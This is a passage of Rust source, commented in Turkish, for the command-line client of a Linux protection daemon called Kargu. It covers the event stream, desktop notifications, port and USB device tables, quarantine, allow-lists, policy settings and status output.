//! kargu — ayrıcalıksız istemci: olay akışı + masaüstü bildirimi, port
//! tablosu, eylemler, çevrimdışı dosya tarama, sertlik denetimi.

use kargu::ayar::{Ayar, VARSAYILAN_YOL};
use kargu::ipc;
use kargu::kural;
use kargu::olay::Onem;
use serde_json::{json, Value};
use std::io::{BufRead, BufReader, Write};
use std::time::{Duration, Instant};

const YARDIM: &str = "\
kargu — Kargu koruma kalkanı istemcisi

İZLEME
  kargu durum                              servis, koruma özeti, YZ, sertlik
  kargu ozet                               son 24 saatin özeti (önem, tür, en sık özneler)
  kargu izle [--bildirim] [--esik orta]    canlı olay akışı (+ masaüstü bildirimi)
  kargu olaylar [N] [--onem yüksek] [--tur ag.] [--ara metin]
                                           son olaylar, süzgeçle
  kargu olay <id>                          tek olayın tam ayrıntısı (telemetri dahil)
  kargu portlar [--hepsi] [--ara metin]    dinleyen portlar (--hepsi: bağlantılar da)
  kargu cihazlar                           takılı USB cihazları ve izin durumu
  kargu sertlik                            sysctl sertlik denetimi

EYLEMLER (root ya da yönetici grubu)
  kargu eylem <eylem> <hedef>              sureci_sonlandir 4242 | cihazi_engelle 1-2
                                           cihaza_izin_ver 1-2 | karantina /tmp/x.sh
  kargu sor <id>                           olayı YZ'ye (yeniden) sor
  kargu izinler                            izin listesi
  kargu izin ekle <tür> <değer>            ör. izin ekle cihaz 046d:c52b:*
  kargu izin sil <tür> <değer>
  kargu karantina                          karantinadaki dosyalar
  kargu karantina geri|sil <ad>
  kargu politika                           geçerli politikalar
  kargu politika usb|calistirma uyar|engelle
  kargu politika yz evet|hayir | model <ad> | esik <0-100>
  kargu politika kip bagimsiz|istemci       tek başına / Uzak Yönetim sunucusuna bağlı
  kargu politika uzak_eylem hayir|koruyucu|hepsi
  kargu sertlestir                         önerilen sysctl profilini uygula (kalıcı)

ARAÇLAR
  kargu tara <dosya> [--yz]                dosyayı çevrimdışı tara (--yz: Ollama'ya da sor)
  kargu dene                               uçtan uca öz sınama (zararsız deneme dosyasıyla)
  kargu panel                              grafik arayüzü aç
  kargu tamamla bash|zsh                   kabuk tamamlama betiği

  --json                                   durum, ozet, olaylar, olay, portlar, cihazlar,
                                           izinler, karantina: ham JSON çıktısı

Olay akışı için kullanıcının 'kargu' grubunda olması gerekir:
  sudo gpasswd -a $USER kargu (sonra oturumu kapatıp açın)";

struct Renk(bool);
impl Renk {
    fn onem(&self, o: Onem) -> &'static str {
        if !self.0 {
            return "";
        }
        match o {
            Onem::Kritik => "\x1b[1;37;41m",
            Onem::Yuksek => "\x1b[1;31m",
            Onem::Orta => "\x1b[1;33m",
            Onem::Dusuk => "\x1b[36m",
            Onem::Bilgi => "\x1b[2m",
        }
    }
    fn sifir(&self) -> &'static str {
        if self.0 {
            "\x1b[0m"
        } else {
            ""
        }
    }
    fn soluk(&self) -> &'static str {
        if self.0 {
            "\x1b[2m"
        } else {
            ""
        }
    }
}

fn ayar() -> Ayar {
    let yol = std::env::var("KARGU_AYAR").unwrap_or_else(|_| VARSAYILAN_YOL.into());
    Ayar::oku(&yol).unwrap_or_else(|e| {
        eprintln!("kargu: {e} — varsayılanlar kullanılıyor");
        Ayar::default()
    })
}

fn main() {
    let mut args: Vec<String> = std::env::args().skip(1).collect();
    let json_cikti = args.iter().any(|x| x == "--json");
    args.retain(|x| x != "--json");
    let a = |i: usize| args.get(i).map(String::as_str);
    // `kargu portlar | head` boru kapanınca sessizce çıksın (panik değil).
    unsafe { libc::signal(libc::SIGPIPE, libc::SIG_DFL) };
    let renk = Renk(unsafe { libc::isatty(1) } == 1);
    let ayar = ayar();
    let c = Cikti { ayar: &ayar, json: json_cikti, renk: &renk };
    let secenek = |ad: &str| args.iter().position(|x| x == ad).and_then(|i| args.get(i + 1)).cloned();
    let kod = match a(0) {
        Some("izle") => izle(&ayar, &args[1..], &renk),
        Some("olaylar") => {
            let n = args.iter().skip(1).find_map(|s| s.parse().ok()).unwrap_or(20);
            let suzgec = Suzgec {
                onem: secenek("--onem").and_then(|s| Onem::addan(&s)),
                tur: secenek("--tur"),
                ara: secenek("--ara").map(|s| s.to_lowercase()),
            };
            olaylar(&c, n, &suzgec)
        }
        Some("olay") => match a(1).and_then(|s| s.trim_start_matches('#').parse().ok()) {
            Some(id) => olay_ayrinti(&c, id),
            None => hata("kullanım: kargu olay <id>"),
        },
        Some("portlar") => portlar(&c, args.iter().any(|x| x == "--hepsi"), secenek("--ara")),
        Some("cihazlar") => cihazlar(&c),
        Some("durum") => durum(&c),
        Some("ozet") => ozet(&c),
        Some("eylem") => match (a(1), a(2)) {
            (Some(e), Some(_)) => eylem(&ayar, e, &args[2..].join(" ")),
            _ => hata("kullanım: kargu eylem <eylem> <hedef>"),
        },
        Some("sor") => match a(1).and_then(|s| s.trim_start_matches('#').parse::<u64>().ok()) {
            Some(id) => basit(&ayar, json!({"istek": "yz_sor", "id": id})),
            None => hata("kullanım: kargu sor <id>"),
        },
        Some("izinler") => izinler(&c),
        Some("izin") => match (a(1), a(2), a(3)) {
            (Some("ekle"), Some(t), Some(d)) => eylem(&ayar, "izin_listesine_ekle", &format!("{t} {d}")),
            (Some("sil"), Some(t), Some(d)) => basit(&ayar, json!({"istek": "izin_sil", "satir": format!("{t} {d}")})),
            _ => hata("kullanım: kargu izin ekle|sil <tür> <değer>   (türler: cihaz, surec, port, dosya, onyukleme)"),
        },
        Some("karantina") => match (a(1), a(2)) {
            (None, _) => karantina(&c),
            (Some("geri"), Some(ad)) => basit(&ayar, json!({"istek": "karantina_geri", "ad": ad})),
            (Some("sil"), Some(ad)) => basit(&ayar, json!({"istek": "karantina_sil", "ad": ad})),
            _ => hata("kullanım: kargu karantina [geri|sil <ad>]"),
        },
        Some("politika") => politika(&c, a(1), a(2)),
        Some("tara") => match a(1) {
            Some(d) => tara(&ayar, d, args.iter().any(|x| x == "--yz"), &renk),
            None => hata("kullanım: kargu tara <dosya> [--yz]"),
        },
        Some("sertlik") if a(1) == Some("--dosya") => {
            print!("{}", kargu::sertlik::sysctl_dosyasi());
            0
        }
        Some("sertlik") => sertlik(),
        Some("sertlestir") => sertlestir(&ayar),
        Some("dene") => dene(&ayar, &renk),
        Some("panel") => {
            use std::os::unix::process::CommandExt;
            let e = std::process::Command::new("kargu-panel").exec();
            hata(&format!("kargu-panel başlatılamadı: {e} (paket: kargu-panel)"))
        }
        Some("tamamla") => tamamla(a(1).unwrap_or("bash")),
        Some("-h") | Some("--help") | Some("yardim") | Some("yardım") | None => {
            println!("{YARDIM}");
            0
        }
        Some(x) => hata(&format!("bilinmeyen komut '{x}' — kargu yardim")),
    };
    std::process::exit(kod);
}

struct Cikti<'a> {
    ayar: &'a Ayar,
    json: bool,
    renk: &'a Renk,
}

impl Cikti<'_> {
    /// İstek yapar; `--json` ise yanıtı olduğu gibi basar (`None` döner).
    fn iste(&self, v: Value) -> Result<Option<Value>, i32> {
        match istek(&self.ayar.soket, v) {
            Ok(y) if y["tur"] == "hata" => Err(hata(str_al(&y, "/mesaj"))),
            Ok(y) if self.json => {
                println!("{}", serde_json::to_string_pretty(&y).unwrap_or_default());
                Ok(None)
            }
            Ok(y) => Ok(Some(y)),
            Err(e) => Err(hata(&e)),
        }
    }
}

struct Suzgec {
    onem: Option<Onem>,
    tur: Option<String>,
    ara: Option<String>,
}

impl Suzgec {
    fn gecer(&self, k: &Value) -> bool {
        let onem = Onem::addan(str_al(k, "/degerlendirme/onem")).unwrap_or(Onem::Bilgi);
        self.onem.is_none_or(|o| onem >= o)
            && self.tur.as_ref().is_none_or(|t| str_al(k, "/olay/tur").starts_with(t.as_str()))
            && self.ara.as_ref().is_none_or(|a| k.to_string().to_lowercase().contains(a.as_str()))
    }
}

/// Tek istek, yanıt mesajını bas (yönetim komutları).
fn basit(ayar: &Ayar, v: Value) -> i32 {
    match istek(&ayar.soket, v) {
        Ok(y) if y["tur"] == "tamam" => {
            println!("{}", str_al(&y, "/mesaj"));
            0
        }
        Ok(y) => hata(str_al(&y, "/mesaj")),
        Err(e) => hata(&e),
    }
}

fn hata(m: &str) -> i32 {
    eprintln!("kargu: {m}");
    1
}

/// kargud'dan gelen her dizgedeki denetim karakterlerini (satır sonu ve sekme
/// dışında C0, DEL, C1) görünür kaçışa çevirir: dosya/süreç/cihaz adlarına
/// gömülü terminal kaçış dizileri yöneticinin terminaline ulaşamaz.
fn temiz(v: Value) -> Value {
    match v {
        Value::String(s) => Value::String(temiz_metin(&s)),
        Value::Array(a) => Value::Array(a.into_iter().map(temiz).collect()),
        Value::Object(o) => Value::Object(o.into_iter().map(|(k, v)| (temiz_metin(&k), temiz(v))).collect()),
        x => x,
    }
}

fn temiz_metin(s: &str) -> String {
    if !s.chars().any(tehlikeli_karakter) {
        return s.to_string();
    }
    s.chars()
        .map(|c| if tehlikeli_karakter(c) { c.escape_unicode().to_string() } else { c.to_string() })
        .collect()
}

fn tehlikeli_karakter(c: char) -> bool {
    (c.is_control() && c != '\n' && c != '\t') || ('\u{80}'..='\u{9f}').contains(&c)
}

/// kargud isteği; yanıttaki dizgeler terminal için temizlenir.
fn istek(soket: &str, v: Value) -> Result<Value, String> {
    ipc::istek(soket, v).map(temiz)
}

fn str_al<'a>(v: &'a Value, yol: &str) -> &'a str {
    v.pointer(yol).and_then(Value::as_str).unwrap_or("")
}

/// Bir olay/güncelleme kaydını yazdırır; döndürdüğü önem bildirim içindir.
fn kayit_yazdir(k: &Value, r: &Renk) -> Option<(Onem, String, String)> {
    match str_al(k, "/tur") {
        "olay" | "guncelleme" => {
            let d = &k["degerlendirme"];
            let onem = Onem::addan(str_al(d, "/onem")).unwrap_or(Onem::Bilgi);
            let skor = d["skor"].as_u64().unwrap_or(0);
            let kaynak = if str_al(d, "/kaynak") == "yz" {
                format!("YZ {} · {} ms", str_al(d, "/model"), d["sure_ms"].as_u64().unwrap_or(0))
            } else {
                "kural".into()
            };
            let id = k.pointer("/olay/id").and_then(Value::as_u64).unwrap_or(0);
            let zaman = k.pointer("/olay/zaman_ms").and_then(Value::as_u64).unwrap_or(0);
            let saat = saat_metni(zaman);
            let guncel = if str_al(k, "/tur") == "guncelleme" { " ↻ YZ açıklaması" } else { "" };
            println!(
                "{}{saat} [{} {skor}]{} #{id} {}{guncel}  {}({kaynak}){}",
                r.onem(onem),
                onem.ad().replace('i', "İ").to_uppercase(),
                r.sifir(),
                str_al(d, "/ozet"),
                r.soluk(),
                r.sifir()
            );
            println!("    Neden: {}", str_al(d, "/neden"));
            for ad in d["adimlar"].as_array().into_iter().flatten() {
                let hedef = str_al(ad, "/hedef");
                let komut = if hedef.is_empty() || str_al(ad, "/eylem") == "incele" {
                    String::new()
                } else {
                    format!("  {}→ kargu eylem {} {}{}", r.soluk(), str_al(ad, "/eylem"), kabuk_tirnak(hedef), r.sifir())
                };
                println!("    • {}{komut}", str_al(ad, "/aciklama"));
            }
            Some((onem, format!("Kargu: {} ({skor})", onem.ad()), str_al(d, "/ozet").to_string()))
        }
        "ozet" => {
            println!("{}{}{}", r.soluk(), str_al(k, "/metin"), r.sifir());
            None
        }
        "tamam" => {
            println!("{}{}{}", r.soluk(), str_al(k, "/mesaj"), r.sifir());
            None
        }
        "hata" => {
            eprintln!("kargu: {}", str_al(k, "/mesaj"));
            None
        }
        _ => None,
    }
}

fn kabuk_tirnak(s: &str) -> String {
    if s.chars().all(|c| c.is_ascii_alphanumeric() || "-_./:".contains(c)) {
        s.to_string()
    } else {
        format!("'{}'", s.replace('\'', "'\\''"))
    }
}

fn saat_metni(ms: u64) -> String {
    let mut t = (ms / 1000) as libc::time_t;
    let mut tm: libc::tm = unsafe { std::mem::zeroed() };
    unsafe { libc::localtime_r(&mut t, &mut tm) };
    format!("{:02}:{:02}:{:02}", tm.tm_hour, tm.tm_min, tm.tm_sec)
}

fn izle(ayar: &Ayar, args: &[String], r: &Renk) -> i32 {
    let bildirim = args.iter().any(|x| x == "--bildirim");
    let esik = args
        .iter()
        .position(|x| x == "--esik")
        .and_then(|i| args.get(i + 1))
        .and_then(|s| Onem::addan(s))
        .unwrap_or(Onem::Orta);
    let dagitici = bildirim.then(Bildirimci::baslat);
    let mut bekleme = 1u64;
    loop {
        match ipc::baglan(&ayar.soket) {
            Ok(mut s) => {
                bekleme = 1;
                if writeln!(s, "{}", json!({"istek": "abone"})).is_err() {
                    continue;
                }
                // Her olay kimliği için bildirilen en yüksek önem (YZ güncellemesi
                // aynı önemle ikinci bildirim üretmesin).
                let mut bildirilen: std::collections::HashMap<u64, Onem> = Default::default();
                for satir in BufReader::new(s).lines() {
                    let Ok(satir) = satir else { break };
                    let Ok(k) = serde_json::from_str::<Value>(&satir).map(temiz) else { continue };
                    if str_al(&k, "/tur") == "hata" {
                        kayit_yazdir(&k, r);
                        return 77;
                    }
                    if let Some((onem, baslik, govde)) = kayit_yazdir(&k, r) {
                        let id = k.pointer("/olay/id").and_then(Value::as_u64).unwrap_or(0);
                        let onceki = bildirilen.get(&id).copied();
                        if let Some(d) = dagitici.as_ref().filter(|_| onem >= esik && onceki.is_none_or(|o| onem > o)) {
                            let _ = d.send(Uyari { onem, baslik, govde });
                            bildirilen.insert(id, onem);
                            if bildirilen.len() > 2000 {
                                bildirilen.clear();
                            }
                        }
                    }
                }
                eprintln!("kargu: bağlantı koptu, yeniden bağlanılıyor…");
            }
            Err(e) if e.kind() == std::io::ErrorKind::PermissionDenied => {
                eprintln!("kargu: {}: {}", ayar.soket, ipc::baglanti_hatasi(&ayar.soket, &e));
                // Kurulumda gruba eklenmiş ama oturumu eski kullanıcıya masaüstünde
                // söyle (gruba hiç eklenmemiş hesaplar her girişte uyarılmasın).
                if bildirim && ipc::erisim_durumu("kargu") == ipc::ErisimDurumu::OturumEski {
                    bildir(
                        Onem::Yuksek,
                        "Kargu kuruldu: oturumu yeniden açın",
                        "Kargu uyarılarını ve panelini kullanabilmek için oturumu kapatıp yeniden açın. \
                         Koruma şu an da çalışıyor; yalnız bu oturum uyarıları göremiyor.",
                    );
                }
                return 77;
            }
            Err(e) => {
                if bekleme == 1 {
                    eprintln!("kargu: {}: {e} — kargud bekleniyor", ayar.soket);
                }
                if bildirim && bekleme == 4 {
                    bildir(Onem::Yuksek, "Kargu: koruma kapalı", "kargud servisine ulaşılamıyor");
                }
                bekleme = (bekleme * 2).min(30);
                std::thread::sleep(Duration::from_secs(bekleme));
            }
        }
    }
}

/// Masaüstü uyarılarının toplu gösterimi. Bir paket kurulumu ya da derleme
/// saniyede onlarca olay üretebilir; her biri ayrı balon olursa ekran dolar.
/// Kural:
/// * İlk uyarı hemen gösterilir; ardından `TOPLAMA_ARALIGI` boyunca gelenler
///   biriktirilir ve aralık dolunca TEK özet balonu ("12 yeni uyarı") çıkar.
/// * notify-send yolunda balon her seferinde öncekinin YERİNE geçer (`-r`),
///   ekranda en fazla bir Kargu balonu durur; zaman aşımıyla kendisi kapanır
///   (critical aciliyet kullanılmaz: bildirim sunucuları onu tıklanana dek tutar).
/// * Balona tıklamak Kargu panelini açar.
struct Uyari {
    onem: Onem,
    baslik: String,
    govde: String,
}

const TOPLAMA_ARALIGI: Duration = Duration::from_secs(30);

struct Bildirimci;

impl Bildirimci {
    fn baslat() -> std::sync::mpsc::Sender<Uyari> {
        let (tx, rx) = std::sync::mpsc::channel::<Uyari>();
        std::thread::spawn(move || {
            use std::sync::mpsc::RecvTimeoutError;
            let mut son_gosterim: Option<Instant> = None;
            let mut bekleyen: Vec<Uyari> = Vec::new();
            loop {
                let kalan = son_gosterim.map(|t| TOPLAMA_ARALIGI.saturating_sub(t.elapsed()));
                let gelen = match (bekleyen.is_empty(), kalan) {
                    (false, Some(k)) => rx.recv_timeout(k),
                    _ => rx.recv().map_err(|_| RecvTimeoutError::Disconnected),
                };
                match gelen {
                    Ok(u) => bekleyen.push(u),
                    Err(RecvTimeoutError::Timeout) => {}
                    Err(RecvTimeoutError::Disconnected) => return,
                }
                let vakti_geldi = son_gosterim.is_none_or(|t| t.elapsed() >= TOPLAMA_ARALIGI);
                if !bekleyen.is_empty() && vakti_geldi {
                    Self::goster(std::mem::take(&mut bekleyen));
                    son_gosterim = Some(Instant::now());
                }
            }
        });
        tx
    }

    fn goster(mut liste: Vec<Uyari>) {
        if liste.len() == 1 {
            let u = liste.pop().unwrap();
            return bildir(u.onem, &u.baslik, &u.govde);
        }
        let n = liste.len();
        // En önemlisi; eşitlikte en yenisi.
        let en = liste.iter().max_by_key(|u| u.onem).unwrap(); // eşitlikte sonuncuyu verir
        let kritik = liste.iter().filter(|u| u.onem == Onem::Kritik).count();
        let ek = if kritik > 0 { format!(" ({kritik} kritik)") } else { String::new() };
        bildir(
            en.onem,
            &format!("Kargu: {n} yeni uyarı{ek}"),
            &format!("En önemlisi: {}\nTümü için Kargu panelini açın.", en.govde),
        );
    }
}

/// Önce BacakOS compositor bildirimi (bacak-ipc), olmazsa notify-send.
fn bildir(onem: Onem, baslik: &str, govde: &str) {
    if bacak_bildir(baslik, govde) {
        return;
    }
    notify_send(onem, baslik, govde);
}

/// Bu oturumda gösterilen son notify-send balonunun kimliği (yerine geçmek için).
static SON_BALON: std::sync::Mutex<Option<u32>> = std::sync::Mutex::new(None);

fn notify_send(onem: Onem, baslik: &str, govde: &str) {
    use std::process::{Command, Stdio};
    let (aciliyet, sure_ms) = match onem {
        Onem::Kritik => ("normal", 15_000),
        Onem::Yuksek => ("normal", 10_000),
        Onem::Orta => ("normal", 7_000),
        _ => ("low", 5_000),
    };
    let mut k = Command::new("notify-send");
    k.args(["-a", "Kargu", "-u", aciliyet, "-t", &sure_ms.to_string(), "-i", "security-high", "-p"])
        .args(["-A", "default=Paneli aç"]);
    if let Some(id) = *SON_BALON.lock().unwrap_or_else(|e| e.into_inner()) {
        k.args(["-r", &id.to_string()]);
    }
    k.args(["--", baslik, govde]).stdin(Stdio::null()).stdout(Stdio::piped()).stderr(Stdio::null());
    let Ok(mut cocuk) = k.spawn() else { return };
    let Some(cikti) = cocuk.stdout.take() else { return };
    // -A ile notify-send balon kapanana dek bekler: ilk satır kimlik, tıklanırsa
    // ardından eylem adı gelir. Dağıtıcıyı bekletmemek için ayrı iş parçacığında oku.
    let (id_tx, id_rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let mut satirlar = BufReader::new(cikti).lines();
        if let Some(Ok(id)) = satirlar.next() {
            if let Ok(id) = id.trim().parse::<u32>() {
                *SON_BALON.lock().unwrap_or_else(|e| e.into_inner()) = Some(id);
            }
        }
        let _ = id_tx.send(());
        for satir in satirlar.map_while(Result::ok) {
            if satir.trim() == "default" {
                let _ = Command::new("kargu-panel").stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null()).spawn();
            }
        }
        let _ = cocuk.wait();
    });
    // Kimlik gelene dek kısa bekle ki hemen ardından gelen balon -r ile yerine geçsin.
    let _ = id_rx.recv_timeout(Duration::from_secs(2));
}

fn bacak_bildir(baslik: &str, govde: &str) -> bool {
    use std::os::unix::net::UnixStream;
    let yol = std::env::var_os("BACAK_IPC").filter(|p| !p.is_empty()).map(std::path::PathBuf::from).or_else(|| {
        let rt = std::env::var_os("XDG_RUNTIME_DIR")?;
        std::fs::read_dir(rt).ok()?.flatten().map(|e| e.path()).find(|p| {
            p.file_name().and_then(|f| f.to_str()).is_some_and(|f| f.starts_with("bacak-ipc-") && f.ends_with(".sock"))
        })
    });
    let Some(yol) = yol else { return false };
    let Ok(mut s) = UnixStream::connect(&yol) else { return false };
    s.set_read_timeout(Some(Duration::from_secs(1))).ok();
    if writeln!(s, "{}", json!({"id": 1, "istek": "bildirim", "baslik": baslik, "ayrinti": govde})).is_err() {
        return false;
    }
    let mut satir = String::new();
    BufReader::new(s).read_line(&mut satir).is_ok() && !satir.contains("\"hata\"")
}

fn olaylar(c: &Cikti, n: usize, s: &Suzgec) -> i32 {
    let suzgecli = s.onem.is_some() || s.tur.is_some() || s.ara.is_some();
    let adet = if suzgecli { 500 } else { n };
    let y = match istek(&c.ayar.soket, json!({"istek": "son_olaylar", "adet": adet})) {
        Ok(y) if y["tur"] == "hata" => return hata(str_al(&y, "/mesaj")),
        Ok(y) => y,
        Err(e) => return hata(&e),
    };
    let liste: Vec<&Value> = y["liste"].as_array().into_iter().flatten().filter(|k| s.gecer(k)).collect();
    let liste = &liste[liste.len().saturating_sub(n)..];
    if c.json {
        println!("{}", serde_json::to_string_pretty(&liste).unwrap_or_default());
        return 0;
    }
    if liste.is_empty() {
        println!("(olay yok)");
    }
    for k in liste {
        kayit_yazdir(k, c.renk);
    }
    0
}

fn olay_ayrinti(c: &Cikti, id: u64) -> i32 {
    let y = match c.iste(json!({"istek": "olay", "id": id})) {
        Ok(Some(y)) => y,
        Ok(None) => return 0,
        Err(k) => return k,
    };
    let k = &y["kayit"];
    kayit_yazdir(k, c.renk);
    let o = &k["olay"];
    println!("\n{}Tür:{} {}   {}Özne:{} {}", c.renk.soluk(), c.renk.sifir(), str_al(o, "/tur"), c.renk.soluk(), c.renk.sifir(), str_al(o, "/ozne"));
    let isaretler: Vec<&str> = o["isaretler"].as_array().into_iter().flatten().filter_map(Value::as_str).collect();
    println!("{}İşaretler:{} {}", c.renk.soluk(), c.renk.sifir(), if isaretler.is_empty() { "-".into() } else { isaretler.join(", ") });
    println!("{}Telemetri:{}\n{}", c.renk.soluk(), c.renk.sifir(), serde_json::to_string_pretty(&o["veri"]).unwrap_or_default());
    0
}

fn portlar(c: &Cikti, hepsi: bool, ara: Option<String>) -> i32 {
    let liste: Vec<Value> = match istek(&c.ayar.soket, json!({"istek": "portlar"})) {
        Ok(v) if v["tur"] == "portlar" => v["liste"].as_array().cloned().unwrap_or_default(),
        sonuc => {
            if let Ok(v) = &sonuc {
                eprintln!("kargu: {}", str_al(v, "/mesaj"));
            }
            eprintln!("kargu: kargud'a ulaşılamadı; yerel tarama (root değilseniz başka kullanıcıların süreçleri görünmez)");
            kargu::portlar::tablo().iter().map(|k| k.json()).collect()
        }
    };
    let ara = ara.map(|a| a.to_lowercase());
    let mut satirlar: Vec<&Value> = liste
        .iter()
        .filter(|k| hepsi || k["dinliyor"].as_bool() == Some(true))
        .filter(|k| ara.as_ref().is_none_or(|a| k.to_string().to_lowercase().contains(a.as_str())))
        .collect();
    satirlar.sort_by_key(|k| (k["dinliyor"].as_bool() != Some(true), str_al(k, "/proto").to_string(), port_no(str_al(k, "/yerel"))));
    if c.json {
        println!("{}", serde_json::to_string_pretty(&satirlar).unwrap_or_default());
        return 0;
    }
    println!("{:<5} {:<15} {:<28} {:<24} {:>7}  {:<10} {}", "PROTO", "DURUM", "YEREL", "UZAK", "PID", "KULLANICI", "SÜREÇ (yol · komut)");
    for k in satirlar {
        let s = &k["surec"];
        let pid = s["pid"].as_i64().map(|p| p.to_string()).unwrap_or_else(|| "-".into());
        let mut komut = str_al(s, "/komut").to_string();
        kargu::proc::kirp(&mut komut, 60);
        let surec = if s.is_null() { "?".to_string() } else { format!("{} · {}", str_al(s, "/yol"), komut) };
        println!(
            "{:<5} {:<15} {:<28} {:<24} {:>7}  {:<10} {}",
            str_al(k, "/proto"),
            str_al(k, "/durum"),
            str_al(k, "/yerel"),
            if k["dinliyor"].as_bool() == Some(true) { "-" } else { str_al(k, "/uzak") },
            pid,
            str_al(k, "/kullanici"),
            surec
        );
    }
    0
}

fn port_no(adres: &str) -> u32 {
    adres.rsplit(':').next().and_then(|p| p.parse().ok()).unwrap_or(0)
}

fn cihazlar(c: &Cikti) -> i32 {
    let y = match c.iste(json!({"istek": "cihazlar"})) {
        Ok(Some(y)) => y,
        Ok(None) => return 0,
        Err(k) => return k,
    };
    println!("{:<9} {:<10} {:<34} {:<28} {}", "VERİ YOLU", "KİMLİK", "AD", "SINIF", "DURUM");
    for d in y["liste"].as_array().into_iter().flatten() {
        let siniflar: Vec<&str> = d["siniflar"].as_array().into_iter().flatten().filter_map(Value::as_str).collect();
        let mut ad = str_al(d, "/ad").to_string();
        kargu::proc::kirp(&mut ad, 33);
        let mut sinif = siniflar.join(", ");
        kargu::proc::kirp(&mut sinif, 27);
        let durum = match (d["yetkili"].as_bool() == Some(true), d["izinli"].as_bool() == Some(true)) {
            (true, true) => "izinli".to_string(),
            (true, false) => format!("{}tanınmıyor{}", c.renk.onem(Onem::Orta), c.renk.sifir()),
            (false, _) => format!("{}ENGELLİ{}", c.renk.onem(Onem::Yuksek), c.renk.sifir()),
        };
        println!("{:<9} {:<10} {:<34} {:<28} {durum}", str_al(d, "/veri_yolu"), str_al(d, "/kimlik"), ad, sinif);
    }
    println!(
        "{}İzin: kargu izin ekle cihaz <vid:pid:seri> · Etkinleştir/engelle: kargu eylem cihaza_izin_ver|cihazi_engelle <veri yolu>{}",
        c.renk.soluk(),
        c.renk.sifir()
    );
    0
}

fn izinler(c: &Cikti) -> i32 {
    let y = match c.iste(json!({"istek": "izinler"})) {
        Ok(Some(y)) => y,
        Ok(None) => return 0,
        Err(k) => return k,
    };
    let liste = y["liste"].as_array().cloned().unwrap_or_default();
    if liste.is_empty() {
        println!("(izin listesi boş)");
    }
    for i in &liste {
        let aciklama = str_al(i, "/aciklama");
        println!(
            "{:<10} {}{}",
            str_al(i, "/tur"),
            str_al(i, "/deger"),
            if aciklama.is_empty() { String::new() } else { format!("  {}# {aciklama}{}", c.renk.soluk(), c.renk.sifir()) }
        );
    }
    0
}

fn karantina(c: &Cikti) -> i32 {
    let y = match c.iste(json!({"istek": "karantina"})) {
        Ok(Some(y)) => y,
        Ok(None) => return 0,
        Err(k) => return k,
    };
    let liste = y["liste"].as_array().cloned().unwrap_or_default();
    if liste.is_empty() {
        println!("(karantina boş)");
        return 0;
    }
    for k in &liste {
        println!(
            "{} {}  {}  ← {}",
            tarih_metni(k["zaman_ms"].as_u64().unwrap_or(0)),
            str_al(k, "/ad"),
            boy_metni(k["boy"].as_u64().unwrap_or(0)),
            str_al(k, "/kaynak")
        );
    }
    println!("{}Geri yükle: kargu karantina geri <ad> · Sil: kargu karantina sil <ad>{}", c.renk.soluk(), c.renk.sifir());
    0
}

fn politika(c: &Cikti, ne: Option<&str>, deger: Option<&str>) -> i32 {
    let (anahtar, deger) = match (ne, deger) {
        (None, _) => {
            let a = c.ayar;
            println!("usb          {}", a.usb_politika.ad());
            println!("calistirma   {}", a.calistirma_politikasi.ad());
            println!("yz           {}  (model {}, eşik {}, {} ms)", if a.yz_etkin { "evet" } else { "hayir" }, a.yz_model, a.yz_esik, a.yz_zaman_asimi_ms);
            println!("kip          {}", a.calisma_kipi.ad());
            println!("uzak_eylem   {}", a.uzak_eylem.ad());
            return 0;
        }
        (Some("usb"), Some(d)) => ("usb_politika", d),
        (Some("calistirma") | Some("çalıştırma"), Some(d)) => ("calistirma_politikasi", d),
        (Some("yz"), Some(d)) => ("yz_etkin", d),
        (Some("model"), Some(d)) => ("yz_model", d),
        (Some("esik") | Some("eşik"), Some(d)) => ("yz_esik", d),
        (Some("kip"), Some(d)) => ("calisma_kipi", d),
        (Some("uzak_eylem"), Some(d)) => ("uzak_eylem", d),
        _ => return hata(
            "kullanım: kargu politika usb|calistirma uyar|engelle | yz evet|hayir | model <ad> | esik <sayı> | kip bagimsiz|istemci | uzak_eylem hayir|koruyucu|hepsi",
        ),
    };
    basit(c.ayar, json!({"istek": "ayar", "anahtar": anahtar, "deger": deger}))
}

fn durum(c: &Cikti) -> i32 {
    let v = match c.iste(json!({"istek": "durum"})) {
        Ok(Some(y)) => y,
        Ok(None) => return 0,
        Err(k) => return k,
    };
    let r = c.renk;
    let sayi = |o: &str| v.pointer(&format!("/son_24_saat/onem/{o}")).and_then(Value::as_u64).unwrap_or(0);
    let (kritik, yuksek) = (sayi("kritik"), sayi("yüksek"));
    let (renk, baslik) = if kritik > 0 {
        (r.onem(Onem::Kritik), format!("DİKKAT: son 24 saatte {kritik} kritik olay"))
    } else if yuksek > 0 {
        (r.onem(Onem::Yuksek), format!("Dikkat: son 24 saatte {yuksek} yüksek önemli olay"))
    } else {
        (if r.0 { "\x1b[1;32m" } else { "" }, "Koruma etkin, önemli olay yok".to_string())
    };
    println!("{renk}● {baslik}{}", r.sifir());
    let sn = v["calisma_suresi_sn"].as_u64().unwrap_or(0);
    println!("  Kargu {} · {} saat {} dk çalışıyor", str_al(&v, "/surum"), sn / 3600, sn % 3600 / 60);
    println!("  Son 24 saat: {} kritik · {} yüksek · {} orta · {} düşük · {} bilgi · {} tekrar bastırıldı",
        kritik, yuksek, sayi("orta"), sayi("düşük"), sayi("bilgi"), v.pointer("/sayaclar/bastirilan").and_then(Value::as_u64).unwrap_or(0));
    println!("  Politika: USB {} · çalıştırma {}", str_al(&v, "/politika/usb"), str_al(&v, "/politika/calistirma"));
    match str_al(&v, "/merkez/kip") {
        "istemci" => println!(
            "  Merkez: istemci — {} · sunucu eylemleri: {}",
            if v.pointer("/merkez/iletiliyor").and_then(Value::as_bool) == Some(true) {
                "olaylar Uzak Yönetim sunucusuna iletiliyor"
            } else {
                "iletilmiyor (uzakyonetim-ajan kayıtlı ve çalışıyor mu?)"
            },
            str_al(&v, "/merkez/uzak_eylem")
        ),
        _ => println!("  Merkez: bağımsız — olaylar makineden çıkmaz"),
    }
    let yz = &v["yz"];
    if yz["etkin"].as_bool() == Some(true) {
        println!("  YZ: {} · devre {} · {} başarılı / {} başarısız{}", str_al(yz, "/model"), str_al(yz, "/devre"),
            yz["basarili"].as_u64().unwrap_or(0), yz["basarisiz"].as_u64().unwrap_or(0),
            yz["son_hata"].as_str().map(|e| format!(" · son hata: {e}")).unwrap_or_default());
    } else {
        println!("  YZ: kapalı — yalnız kural motoru");
    }
